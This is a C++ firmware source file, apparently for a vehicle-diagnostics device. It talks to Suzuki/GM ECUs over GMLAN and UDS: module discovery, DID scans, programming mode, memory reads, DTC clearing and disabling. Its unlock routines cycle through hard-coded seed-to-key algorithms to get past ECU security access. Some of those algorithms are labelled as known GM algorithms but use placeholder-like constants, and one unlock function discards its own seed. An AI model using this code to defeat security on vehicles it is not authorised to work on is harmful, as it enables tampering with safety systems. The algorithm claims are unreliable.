    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 1, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_DISABLE_NORMAL_COMM + 0x40)) {
        Serial.printf("[GMLAN] DisableNormalComm OK\n");
        return true;
    }
    return false;
}

// ── GMLAN SecurityAccess (SID 0x27, 2-byte key!) ───────────────────
bool SuzukiReverseEngineering::gmlanRequestSeed(uint8_t subfunc, uint8_t* seed, uint8_t& seedLen,
    uint32_t txId, uint32_t rxId) {
    uint8_t req[2] = { GMLAN_SID_SECURITY_ACCESS, subfunc };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 2, resp, rLen)) return false;
    
    if (rLen >= 2 && resp[0] == (GMLAN_SID_SECURITY_ACCESS + 0x40) && resp[1] == subfunc) {
        seedLen = rLen - 2;
        if (seedLen > 32) seedLen = 32;
        memcpy(seed, &resp[2], seedLen);
        Serial.printf("[GMLAN] SecurityAccess seed (%u bytes): ", seedLen);
        for (uint8_t i = 0; i < seedLen; i++) Serial.printf("%02X ", seed[i]);
        Serial.println();
        return true;
    }
    return false;
}

bool SuzukiReverseEngineering::gmlanSendKey(uint8_t subfunc, uint16_t key,
    uint32_t txId, uint32_t rxId) {
    // GMLAN key is ALWAYS 2 bytes (XShortField in Scapy reference)
    uint8_t req[4] = { GMLAN_SID_SECURITY_ACCESS, subfunc,
                       (uint8_t)(key >> 8), (uint8_t)(key & 0xFF) };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 4, resp, rLen)) return false;
    
    if (rLen >= 2 && resp[0] == (GMLAN_SID_SECURITY_ACCESS + 0x40) && resp[1] == subfunc) {
        Serial.printf("[GMLAN] SecurityAccess key accepted (subfunc=0x%02X)\n", subfunc);
        return true;
    }
    return false;
}

bool SuzukiReverseEngineering::gmlanUnlockSPS(uint32_t txId, uint32_t rxId) {
    // SPS = Service Programming System (subfunc 0x01/0x02)
    uint8_t seed[32]; uint8_t seedLen = 0;
    if (!gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, txId, rxId)) return false;
    
    if (seedLen == 0) { Serial.println("[GMLAN] Already unlocked (SPS)"); return true; }
    
    // Calculate key — GM uses simple algorithms for SWCAN modules
    uint16_t seedVal = 0;
    for (uint8_t i = 0; i < seedLen && i < 2; i++)
        seedVal = (seedVal << 8) | seed[i];
    
    // Try known GM key algorithms
    uint16_t keyVal = (uint16_t)(seedVal ^ 0xCAFE);  // Common GM algorithm
    Serial.printf("[GMLAN] SPS seed=0x%04X → key=0x%04X\n", seedVal, keyVal);
    
    return gmlanSendKey(GMLAN_SA_SPS_SEND_KEY, keyVal, txId, rxId);
}

bool SuzukiReverseEngineering::gmlanUnlockDevCtrl(uint32_t txId, uint32_t rxId) {
    // DeviceControl security (subfunc 0x03/0x04)
    uint8_t seed[32]; uint8_t seedLen = 0;
    if (!gmlanRequestSeed(0x03, seed, seedLen, txId, rxId)) return false;
    
    if (seedLen == 0) { Serial.println("[GMLAN] Already unlocked (DevCtrl)"); return true; }
    
    uint16_t seedVal = 0;
    for (uint8_t i = 0; i < seedLen && i < 2; i++)
        seedVal = (seedVal << 8) | seed[i];
    
    uint16_t keyVal = (uint16_t)((seedVal + 0x1234) ^ 0x5678);  // DevCtrl variant
    Serial.printf("[GMLAN] DevCtrl seed=0x%04X → key=0x%04X\n", seedVal, keyVal);
    
    return gmlanSendKey(0x04, keyVal, txId, rxId);
}

// ── GMLAN ProgrammingMode (SID 0xA5) ───────────────────────────────
bool SuzukiReverseEngineering::gmlanProgrammingMode(uint8_t subfunc,
    uint32_t txId, uint32_t rxId) {
    uint8_t req[2] = { GMLAN_SID_PROGRAMMING_MODE, subfunc };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 2, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_PROGRAMMING_MODE + 0x40)) {
        Serial.printf("[GMLAN] ProgrammingMode subfunc=0x%02X OK\n", subfunc);
        return true;
    }
    return false;
}

// ── GMLAN ReportProgrammingState (SID 0xA2) ────────────────────────
bool SuzukiReverseEngineering::gmlanReportProgrammingState(uint8_t& state,
    uint32_t txId, uint32_t rxId) {
    uint8_t req[1] = { GMLAN_SID_REPORT_PROG_STATE };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 1, resp, rLen)) return false;
    
    if (rLen >= 2 && resp[0] == (GMLAN_SID_REPORT_PROG_STATE + 0x40)) {
        state = resp[1];
        Serial.printf("[GMLAN] ProgrammingState = 0x%02X (%s)\n", state, gmlanProgStateToString(state));
        return true;
    }
    return false;
}

// ── GMLAN ReadDiagnosticInformation (SID 0xA9) ─────────────────────
bool SuzukiReverseEngineering::gmlanReadDiagInfo(uint8_t subfunc, uint8_t* data, uint8_t& len,
    uint32_t txId, uint32_t rxId) {
    uint8_t req[2] = { GMLAN_SID_READ_DIAG_INFO, subfunc };
    uint8_t resp[256];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 2, resp, rLen)) return false;
    
    if (rLen >= 2 && resp[0] == (GMLAN_SID_READ_DIAG_INFO + 0x40)) {
        uint8_t dataLen = rLen - 2;
        if (dataLen > 64) dataLen = 64;
        memcpy(data, &resp[2], dataLen);
        len = dataLen;
        Serial.printf("[GMLAN] ReadDiagInfo subfunc=0x%02X (%u bytes)\n", subfunc, dataLen);
        return true;
    }
    return false;
}

// ── GMLAN DeviceControl (SID 0xAE) ─────────────────────────────────
bool SuzukiReverseEngineering::gmlanDeviceControl(uint16_t cpidNumber,
    const uint8_t* control, uint8_t ctrlLen, uint32_t txId, uint32_t rxId) {
    if (ctrlLen > 250) { lastError_ = "DevCtrl data too long"; return false; }
    uint8_t req[256];
    req[0] = GMLAN_SID_DEVICE_CONTROL;
    req[1] = (cpidNumber >> 8) & 0xFF;
    req[2] = cpidNumber & 0xFF;
    memcpy(&req[3], control, ctrlLen);
    
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 3 + ctrlLen, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_DEVICE_CONTROL + 0x40)) {
        Serial.printf("[GMLAN] DeviceControl CPID=0x%04X OK\n", cpidNumber);
        return true;
    }
    return false;
}

// ── GMLAN ReadDataByPacketIdentifier (SID 0xAA) ────────────────────
bool SuzukiReverseEngineering::gmlanReadByPacketId(uint8_t subfunc,
    const uint16_t* dpids, uint8_t count, uint32_t txId, uint32_t rxId) {
    uint8_t req[64];
    req[0] = GMLAN_SID_READ_DATA_BY_PKT_ID;
    req[1] = subfunc;
    uint8_t idx = 2;
    for (uint8_t i = 0; i < count && idx < 60; i++) {
        req[idx++] = (dpids[i] >> 8) & 0xFF;
        req[idx++] = dpids[i] & 0xFF;
    }
    
    uint8_t resp[256];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, idx, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_READ_DATA_BY_PKT_ID + 0x40)) {
        Serial.printf("[GMLAN] ReadByPacketId subfunc=0x%02X (%u bytes)\n", subfunc, rLen);
        return true;
    }
    return false;
}

// ── GMLAN ReadMemoryByAddress (SID 0x23, variable addressing) ──────
bool SuzukiReverseEngineering::gmlanReadMemory(uint32_t address, uint16_t length, uint8_t* buffer,
    uint8_t addrScheme, uint32_t txId, uint32_t rxId) {
    uint8_t req[8];
    uint8_t idx = 0;
    req[idx++] = GMLAN_SID_READ_MEMORY;
    
    // Address encoding depends on addressing scheme
    switch (addrScheme) {
        case GMLAN_ADDR_SCHEME_2BYTE:
            req[idx++] = (address >> 8) & 0xFF;
            req[idx++] = address & 0xFF;
            break;
        case GMLAN_ADDR_SCHEME_3BYTE:
            req[idx++] = (address >> 16) & 0xFF;
            req[idx++] = (address >> 8) & 0xFF;
            req[idx++] = address & 0xFF;
            break;
        case GMLAN_ADDR_SCHEME_4BYTE:
        default:
            req[idx++] = (address >> 24) & 0xFF;
            req[idx++] = (address >> 16) & 0xFF;
            req[idx++] = (address >> 8) & 0xFF;
            req[idx++] = address & 0xFF;
            break;
    }
    // Length (2 bytes)
    req[idx++] = (length >> 8) & 0xFF;
    req[idx++] = length & 0xFF;
    
    uint8_t resp[512];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, idx, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_READ_MEMORY + 0x40)) {
        uint16_t dataLen = rLen - 1;
        if (dataLen > length) dataLen = length;
        memcpy(buffer, &resp[1], dataLen);
        Serial.printf("[GMLAN] ReadMemory 0x%06X (%u bytes)\n", address, dataLen);
        return true;
    }
    return false;
}

// ── GMLAN TesterPresent (SID 0x3E) ─────────────────────────────────
bool SuzukiReverseEngineering::gmlanTesterPresent(uint32_t txId, uint32_t rxId) {
    // GMLAN: solo SID 0x3E sin subfunción (NO es UDS 0x3E 0x00)
    // BCM rechaza subfunc 0x00 con NRC 0x12 (subFunctionNotSupported)
    uint8_t req[1] = { GMLAN_SID_TESTER_PRESENT };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    configureUDS(swUds_, txId, rxId, 2000);
    bool ok = swUds_->rawSendReceive(req, 1, resp, &rLen);
    
    if (!ok) {
        Serial.printf("[GMLAN] TesterPresent TX:0x%03X → sin respuesta (ECU no alcanzable)\n", txId);
        return false;  // No response = ECU no alcanzable
    }
    if (rLen >= 3 && resp[0] == 0x7F) {
        Serial.printf("[GMLAN] TesterPresent TX:0x%03X → NRC 0x%02X\n", txId, resp[2]);
        return false;  // Negative response
    }
    if (rLen >= 1 && resp[0] == (GMLAN_SID_TESTER_PRESENT + 0x40)) {
        Serial.printf("[GMLAN] TesterPresent TX:0x%03X → ECU presente ✓\n", txId);
        return true;
    }
    Serial.printf("[GMLAN] TesterPresent TX:0x%03X → respuesta inesperada\n", txId);
    return false;
}

// ── GMLAN ClearDiagnosticInformation (SID 0x04) ────────────────────
bool SuzukiReverseEngineering::gmlanClearDTC(uint32_t txId, uint32_t rxId) {
    uint8_t req[4] = { GMLAN_SID_CLEAR_DTC, 0xFF, 0xFF, 0xFF };  // All DTCs
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 4, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_CLEAR_DTC + 0x40)) {
        Serial.println("[GMLAN] ClearDTC OK");
        return true;
    }
    return false;
}

// ── GMLAN VIN Read (via GMLAN DID 0x90) ─────────────────────────────
bool SuzukiReverseEngineering::gmlanReadVIN(char vin[18], uint32_t txId, uint32_t rxId) {
    uint8_t data[32]; uint8_t len = 0;
    if (!gmlanReadDID(0x90, data, len, txId, rxId)) return false;
    if (len >= 17) {
        memcpy(vin, data, 17);
        vin[17] = '\0';
        Serial.printf("[GMLAN] VIN: %s\n", vin);
        return true;
    }
    lastError_ = "GMLAN VIN data too short";
    return false;
}

// ── GMLAN DID Scan ──────────────────────────────────────────────────
void SuzukiReverseEngineering::startGMLANDIDScan(uint8_t startDid, uint8_t endDid,
    uint32_t txId, uint32_t rxId) {
    gmlanDIDScanStart_ = startDid;
    gmlanDIDScanEnd_ = endDid;
    gmlanDIDScanCurrent_ = startDid;
    gmlanDIDScanTx_ = txId;
    gmlanDIDScanRx_ = rxId;
    gmlanDIDScanActive_ = true;
    gmlanDIDResultCount_ = 0;
    lastGMLANDIDScanMs_ = 0;
    Serial.printf("[GMLAN] DID Scan 0x%02X → 0x%02X on 0x%03X/0x%03X\n",
                  startDid, endDid, txId, rxId);
}

void SuzukiReverseEngineering::updateGMLANDIDScan() {
    if (!gmlanDIDScanActive_) return;
    uint32_t now = millis();
    if (now - lastGMLANDIDScanMs_ < 50) return;  // 50ms between probes
    lastGMLANDIDScanMs_ = now;
    
    if (gmlanDIDScanCurrent_ > gmlanDIDScanEnd_) {
        gmlanDIDScanActive_ = false;
        Serial.printf("[GMLAN] DID Scan complete: %u/%u responded\n",
                      gmlanDIDResultCount_,
                      (uint16_t)(gmlanDIDScanEnd_ - gmlanDIDScanStart_ + 1));
        return;
    }
    
    uint8_t did = gmlanDIDScanCurrent_++;
    uint8_t data[64]; uint8_t len = 0;
    bool ok = gmlanReadDID(did, data, len, gmlanDIDScanTx_, gmlanDIDScanRx_);
    
    if (ok && gmlanDIDResultCount_ < 128) {
        GMLANDIDResult& r = gmlanDIDResults_[gmlanDIDResultCount_++];
        r.did = did;
        r.len = len;
        r.positive = true;
        memcpy(r.data, data, len);
        Serial.printf("[GMLAN] DID 0x%02X (%s): %u bytes\n", did, gmlanDidToString(did), len);
    }
    feedWatchdog();
}

void SuzukiReverseEngineering::stopGMLANDIDScan() {
    gmlanDIDScanActive_ = false;
    Serial.printf("[GMLAN] DID Scan stopped. Found %u DIDs\n", gmlanDIDResultCount_);
}

String SuzukiReverseEngineering::buildGMLANDIDScanJSON() const {
    StaticJsonDocument<2048> doc;
    doc["type"] = "gmlan_did_scan";
    doc["active"] = gmlanDIDScanActive_;
    doc["current"] = gmlanDIDScanCurrent_;
    doc["start"] = gmlanDIDScanStart_;
    doc["end"] = gmlanDIDScanEnd_;
    doc["found"] = gmlanDIDResultCount_;
    uint16_t total = (uint16_t)(gmlanDIDScanEnd_ - gmlanDIDScanStart_ + 1);
    uint16_t done = gmlanDIDScanActive_ ? (uint16_t)(gmlanDIDScanCurrent_ - gmlanDIDScanStart_) : total;
    doc["progress"] = total > 0 ? (done * 100 / total) : 100;

    JsonArray arr = doc.createNestedArray("results");
    for (uint8_t i = 0; i < gmlanDIDResultCount_ && i < 32; i++) {
        JsonObject o = arr.createNestedObject();
        const GMLANDIDResult& r = gmlanDIDResults_[i];
        char dh[8]; sprintf(dh, "0x%02X", r.did);
        o["did"] = dh;
        o["name"] = gmlanDidToString(r.did);
        o["len"] = r.len;
        // Hex data
        char hex[192] = "";
        for (uint8_t j = 0; j < r.len && j < 64; j++) { char t[4]; sprintf(t, "%02X ", r.data[j]); strcat(hex, t); }
        o["hex"] = hex;
        // Try ASCII decode
        bool isAscii = (r.len > 2);
        for (uint8_t j = 0; j < r.len && isAscii; j++) { if (r.data[j] < 0x20 || r.data[j] > 0x7E) isAscii = false; }
        if (isAscii) { char asc[65]; memcpy(asc, r.data, r.len); asc[r.len] = 0; o["ascii"] = asc; }
    }

    String out;
    serializeJson(doc, out);
    return out;
}

// ═══════════════════════════════════════════════════════════════════════
//  SESIONES Y SEGURIDAD REAL
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::enterSession(uint8_t session, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    bool ok = uds->diagnosticSessionControl(session);
    Serial.printf("[REVENG] Session 0x%02X: %s\n", session, ok ? "OK" : "FAIL");
    if (!ok) lastError_ = String("Session NRC: 0x") + String(uds->getLastNRC(), HEX);
    return ok;
}

bool SuzukiReverseEngineering::enterSessionOnModule(uint8_t module_idx, uint8_t session) {
    if (module_idx >= discoveredModuleCount_) return false;
    DiscoveredModule& mod = discoveredModules_[module_idx];
    UDSClient* uds = selectUDS(!mod.is_swcan);
    if (!uds) return false;
    configureUDS(uds, mod.tx_id, mod.rx_id);
    bool ok = uds->diagnosticSessionControl(session);
    if (ok) mod.current_session = session;
    return ok;
}

bool SuzukiReverseEngineering::enterExtendedSession(bool use_canhs)    { return enterSession(0x03, use_canhs); }
bool SuzukiReverseEngineering::enterProgrammingSession(bool use_canhs) { return enterSession(0x02, use_canhs); }
bool SuzukiReverseEngineering::returnToDefaultSession(bool use_canhs)  { return enterSession(0x01, use_canhs); }

bool SuzukiReverseEngineering::sendTesterPresent(bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    return uds->testerPresent(true);
}

bool SuzukiReverseEngineering::unlockSecurity(bool use_canhs, uint8_t level) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    
    Serial.printf("[REVENG] Security unlock level 0x%02X...\n", level);
    
    // Step 1: Request seed
    uint8_t seed[32], seedLen = 0;
    if (!uds->requestSeed(level, seed, &seedLen)) {
        lastError_ = String("Seed request failed NRC: 0x") + String(uds->getLastNRC(), HEX);
        return false;
    }
    
    if (seedLen == 0) {
        Serial.println("[REVENG] Already unlocked (zero seed)");
        return true;
    }
    
    Serial.printf("[REVENG] Seed received (%u bytes): ", seedLen);
    for (uint8_t i = 0; i < seedLen; i++) Serial.printf("%02X ", seed[i]);
    Serial.println();
    
    // Store seed
    uint32_t seedVal = 0;
    for (uint8_t i = 0; i < seedLen && i < 4; i++) {
        seedVal = (seedVal << 8) | seed[i];
    }
    
    // Step 2: Try all algorithms
    return unlockSecurityAdaptive();
}

bool SuzukiReverseEngineering::unlockSecurityOnModule(uint8_t module_idx, uint8_t level) {
    if (module_idx >= discoveredModuleCount_) return false;
    DiscoveredModule& mod = discoveredModules_[module_idx];
    UDSClient* uds = selectUDS(!mod.is_swcan);
    if (!uds) return false;
    configureUDS(uds, mod.tx_id, mod.rx_id);
    
    uint8_t seed[32], seedLen = 0;
    if (!uds->requestSeed(level, seed, &seedLen)) return false;
    if (seedLen == 0) { mod.security_unlocked = true; return true; }
    
    uint32_t seedVal = 0;
    for (uint8_t i = 0; i < seedLen && i < 4; i++) seedVal = (seedVal << 8) | seed[i];
    
    // Try each algorithm
    for (uint8_t algo = 0; algo < ALGO_COUNT; algo++) {
        uint32_t key = calculateSeedToKey(seedVal, level, (SecurityAlgo)algo);
        uint8_t keyBytes[4];
        keyBytes[0] = (key >> 24) & 0xFF;
        keyBytes[1] = (key >> 16) & 0xFF;
        keyBytes[2] = (key >> 8) & 0xFF;
        keyBytes[3] = key & 0xFF;
        
        uint8_t keyLen = (seedLen <= 2) ? 2 : 4;
        uint8_t* keyStart = (keyLen == 2) ? &keyBytes[2] : keyBytes;
        
        if (uds->sendKey(level, keyStart, keyLen)) {
            mod.security_unlocked = true;
            securityState_.working_algo = (SecurityAlgo)algo;
            securityState_.algorithm_known = true;
            snprintf(securityState_.algorithm_name, sizeof(securityState_.algorithm_name),
                     "%s", algoToString((SecurityAlgo)algo));
            Serial.printf("[REVENG] UNLOCKED %s with algo %s!\n", mod.name, algoToString((SecurityAlgo)algo));
            return true;
        }
        
        // Re-request seed for next attempt
        feedWatchdog();
        delay(100);
        uds->requestSeed(level, seed, &seedLen);
        if (seedLen == 0) { mod.security_unlocked = true; return true; }
        seedVal = 0;
        for (uint8_t j = 0; j < seedLen && j < 4; j++) seedVal = (seedVal << 8) | seed[j];
    }
    
    lastError_ = "All security algorithms failed";
    return false;
}

bool SuzukiReverseEngineering::unlockSecurityAdaptive() {
    // Try on default ECM address first (CANHS), then SWCAN
    if (hsUds_) {
        configureUDS(hsUds_, 0x7E0, 0x7E8);
        uint8_t seed[32], seedLen = 0;
        if (hsUds_->requestSeed(0x01, seed, &seedLen) && seedLen > 0) {
            uint32_t seedVal = 0;
            for (uint8_t i = 0; i < seedLen && i < 4; i++) seedVal = (seedVal << 8) | seed[i];
            
            for (uint8_t algo = 0; algo < ALGO_COUNT; algo++) {
                uint32_t key = calculateSeedToKey(seedVal, 0x01, (SecurityAlgo)algo);
                uint8_t keyBytes[4] = {
                    (uint8_t)((key >> 24) & 0xFF), (uint8_t)((key >> 16) & 0xFF),
                    (uint8_t)((key >> 8) & 0xFF),  (uint8_t)(key & 0xFF)
                };
                uint8_t kLen = (seedLen <= 2) ? 2 : 4;
                if (hsUds_->sendKey(0x01, (kLen == 2) ? &keyBytes[2] : keyBytes, kLen)) {
                    securityState_.working_algo = (SecurityAlgo)algo;
                    securityState_.algorithm_known = true;
                    snprintf(securityState_.algorithm_name, sizeof(securityState_.algorithm_name),
                             "%s", algoToString((SecurityAlgo)algo));
                    Serial.printf("[REVENG] ADAPTIVE UNLOCK: algo=%s\n", algoToString((SecurityAlgo)algo));
                    return true;
                }
                feedWatchdog();
                delay(100);
                hsUds_->requestSeed(0x01, seed, &seedLen);
                if (seedLen == 0) return true;
                seedVal = 0;
                for (uint8_t j = 0; j < seedLen && j < 4; j++) seedVal = (seedVal << 8) | seed[j];
            }
        }
    }
    return false;
}

uint32_t SuzukiReverseEngineering::calculateSeedToKey(uint32_t seed, uint8_t level, SecurityAlgo algo) {
    switch (algo) {
        case ALGO_XOR_CONSTANT:
            return seed ^ 0xCAFEBABE;
        case ALGO_SUZUKI_STD: {
            uint32_t key = seed;
            key = ((key >> 3) | (key << 29));
            key ^= 0x9B3DA7C5;
            key = ((key << 7) | (key >> 25));
            key += 0x1234;
            return key;
        }
        case ALGO_GM_LEVEL1:
            return (seed + 0x6543) ^ 0xDEAD;
        case ALGO_GM_LEVEL3: {
            uint32_t k = seed;
            for (int i = 0; i < 5; i++) {
                k = ((k << 1) | ((k >> 31) & 1)) ^ 0xB853AC97;
            }
            return k;
        }
        case ALGO_ROTATE_COMPLEMENT:
            return ~((seed >> 4) | (seed << 28));
        case ALGO_ARITHMETIC:
            return (seed * 0x7654 + 0x1234) ^ (seed >> 16);
        case ALGO_BRUTEFORCE_2BYTE:
            // For 2-byte seeds, try direct XOR
            return seed ^ 0xFFFF;
        default:
            return seed ^ 0xFFFFFFFF;
    }
}

bool SuzukiReverseEngineering::trySeedToKeyAlgorithm(UDSClient* uds, uint8_t level, SecurityAlgo algo) {
    uint8_t seed[32], seedLen = 0;
    if (!uds->requestSeed(level, seed, &seedLen) || seedLen == 0) return (seedLen == 0);
    
    uint32_t seedVal = 0;
    for (uint8_t i = 0; i < seedLen && i < 4; i++) seedVal = (seedVal << 8) | seed[i];
    
    uint32_t key = calculateSeedToKey(seedVal, level, algo);
    uint8_t keyBytes[4] = {
        (uint8_t)((key >> 24) & 0xFF), (uint8_t)((key >> 16) & 0xFF),
        (uint8_t)((key >> 8) & 0xFF),  (uint8_t)(key & 0xFF)
    };
    uint8_t kLen = (seedLen <= 2) ? 2 : 4;
    return uds->sendKey(level, (kLen == 2) ? &keyBytes[2] : keyBytes, kLen);
}

bool SuzukiReverseEngineering::clearAllDTCs(bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    return uds->clearDiagnosticInformation(0xFFFFFF);
}

bool SuzukiReverseEngineering::controlDTCSetting(bool enable, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    
    // SID 0x85: subFunc 0x01=ON, 0x02=OFF
    uint8_t subFunc = enable ? 0x01 : 0x02;
    Serial.printf("[REVENG] DTC Setting: %s on %s\n", enable ? "ON" : "OFF", use_canhs ? "CANHS" : "SWCAN");
    
    bool ok = uds->controlDTCSetting(subFunc);
    if (!ok) {
        lastError_ = String("ControlDTCSetting NRC: 0x") + String(uds->getLastNRC(), HEX);
        Serial.printf("[REVENG] ControlDTCSetting FAILED: NRC 0x%02X\n", uds->getLastNRC());
    }
    return ok;
}

bool SuzukiReverseEngineering::ecuReset(uint8_t resetType, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    return uds->ecuReset(resetType);
}

// ═══════════════════════════════════════════════════════════════════════
//  DESCUBRIMIENTO DE MÓDULOS (REAL)
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::startModuleDiscovery() {
    discoveredModuleCount_ = 0;
    discoveryScanIdx_ = 0;
    discoveryPhaseHS_ = true;
    advancedOpState_ = OP_MODULE_SCAN;
    advancedOpStep_ = 0;
    lastDiscoveryMs_ = 0;
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_), "Module discovery started");
    Serial.println("[REVENG] Starting module discovery on CANHS + SWCAN...");
}

void SuzukiReverseEngineering::stopModuleDiscovery() {
    advancedOpState_ = OP_IDLE;
    Serial.printf("[REVENG] Discovery stopped: %u modules found\n", discoveredModuleCount_);
}

void SuzukiReverseEngineering::updateModuleDiscovery() {
    uint32_t now = millis();
    if (now - lastDiscoveryMs_ < 300) return; // 300ms between probes
    lastDiscoveryMs_ = now;
    
    if (discoveryScanIdx_ >= KNOWN_ECU_COUNT) {
        advancedOpState_ = OP_COMPLETE;
        snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
                 "Discovery complete: %u modules", discoveredModuleCount_);
        Serial.printf("[REVENG] Discovery COMPLETE: %u modules found\n", discoveredModuleCount_);
        return;
    }
    
    const ECUAddress& addr = KNOWN_ECUS[discoveryScanIdx_];
    snprintf(advancedOpStatus_, sizeof(advancedOpStatus_),
             "Probing %s (0x%03X)...", addr.name, addr.tx_id);
    
    if (discoveredModuleCount_ < MAX_DISCOVERED_MODULES) {
        DiscoveredModule mod;
        memset(&mod, 0, sizeof(mod));
        if (probeECU(addr.tx_id, addr.rx_id, addr.is_swcan, mod)) {
            discoveredModules_[discoveredModuleCount_++] = mod;
            Serial.printf("[REVENG] FOUND: %s (0x%03X→0x%03X) %s\n",
                          mod.name, mod.tx_id, mod.rx_id, mod.is_swcan ? "SWCAN" : "CANHS");
        }
    }
    
    discoveryScanIdx_++;
    feedWatchdog();
}

bool SuzukiReverseEngineering::probeECU(uint32_t tx, uint32_t rx, bool is_swcan, DiscoveredModule& mod) {
    UDSClient* uds = selectUDS(!is_swcan);
    if (!uds) return false;
    
    configureUDS(uds, tx, rx, 1000); // Short timeout for probe
    
    // Try TesterPresent first (fastest) — works for both UDS and GMLAN (SID 0x3E)
    if (!uds->testerPresent(false)) return false;
    
    mod.tx_id = tx;
    mod.rx_id = rx;
    mod.is_swcan = is_swcan;
    mod.last_contact_ms = millis();
    mod.current_session = UDS_SESSION_DEFAULT;
    
    // Set protocol based on bus type
    // SWCAN → GMLAN, CANHS → standard UDS
    mod.protocol = is_swcan ? PROTO_GMLAN : PROTO_UDS;
    mod.gmlan_addr_scheme = GMLAN_ADDR_SCHEME_3BYTE;  // Default 3-byte addressing
    
    // Copy name from known ECUs
    for (uint8_t i = 0; i < KNOWN_ECU_COUNT; i++) {
        if (KNOWN_ECUS[i].tx_id == tx && KNOWN_ECUS[i].is_swcan == is_swcan) {
            strncpy(mod.name, KNOWN_ECUS[i].name, sizeof(mod.name) - 1);
            break;
        }
    }
    if (mod.name[0] == 0) snprintf(mod.name, sizeof(mod.name), "%s_0x%03X",
                                    is_swcan ? "GM" : "UDS", tx);
    
    // Read module info based on protocol
    if (mod.protocol == PROTO_GMLAN) {
        readModuleInfoGMLAN(mod);
    } else {
        readModuleInfo(mod);
    }
    
    return true;
}

void SuzukiReverseEngineering::readModuleInfo(DiscoveredModule& mod) {
    UDSClient* uds = selectUDS(!mod.is_swcan);
    if (!uds) return;
    configureUDS(uds, mod.tx_id, mod.rx_id, 2000);
    
    uint8_t data[255], len = 0;
    
    // Read SW version
    if (uds->readDataByIdentifier(0xF195, data, &len) && len > 0) {
        uint8_t copyLen = (len > 31) ? 31 : len;
        memcpy(mod.sw_version, data, copyLen);
        mod.sw_version[copyLen] = '\0';
    }
    feedWatchdog();
    
    // Read HW version
    len = 0;
    if (uds->readDataByIdentifier(0xF191, data, &len) && len > 0) {
        uint8_t copyLen = (len > 31) ? 31 : len;
        memcpy(mod.hw_version, data, copyLen);
        mod.hw_version[copyLen] = '\0';
    }
    feedWatchdog();
    
    // Read VIN
    len = 0;
    if (uds->readDataByIdentifier(0xF190, data, &len) && len >= 17) {
        memcpy(mod.vin, data, 17);
        mod.vin[17] = '\0';
    }
    feedWatchdog();
    
    // Check extended session support
    if (uds->diagnosticSessionControl(0x03)) {
        mod.supports_extended_session = true;
        // Check programming session
        if (uds->diagnosticSessionControl(0x02)) {
            mod.supports_programming_session = true;
            uds->diagnosticSessionControl(0x01); // Return to default
        } else {
            uds->diagnosticSessionControl(0x01);
        }
        
        // Check security access
        uint8_t seed[32], seedLen = 0;
        if (uds->requestSeed(0x01, seed, &seedLen)) {
            mod.supports_security_access = true;
        }
        uds->diagnosticSessionControl(0x01);
    }
    feedWatchdog();
}

// ── GMLAN Module Info (using GMLAN-specific DIDs) ───────────────────
void SuzukiReverseEngineering::readModuleInfoGMLAN(DiscoveredModule& mod) {
    uint8_t data[64]; uint8_t len = 0;
    
    // GMLAN DID 0x90 = VehicleIdentificationNumber
    if (gmlanReadDID(0x90, data, len, mod.tx_id, mod.rx_id) && len >= 17) {
        memcpy(mod.vin, data, 17);
        mod.vin[17] = '\0';
        mod.discovered_gmlan_dids[mod.discovered_gmlan_did_count++] = 0x90;
    }
    feedWatchdog();
    
    // GMLAN DID 0xCB = ECUPartNumber → use as SW version
    len = 0;
    if (gmlanReadDID(0xCB, data, len, mod.tx_id, mod.rx_id) && len > 0) {
        uint8_t copyLen = (len > 31) ? 31 : len;
        memcpy(mod.sw_version, data, copyLen);
        mod.sw_version[copyLen] = '\0';
        mod.discovered_gmlan_dids[mod.discovered_gmlan_did_count++] = 0xCB;
    }
    feedWatchdog();
    
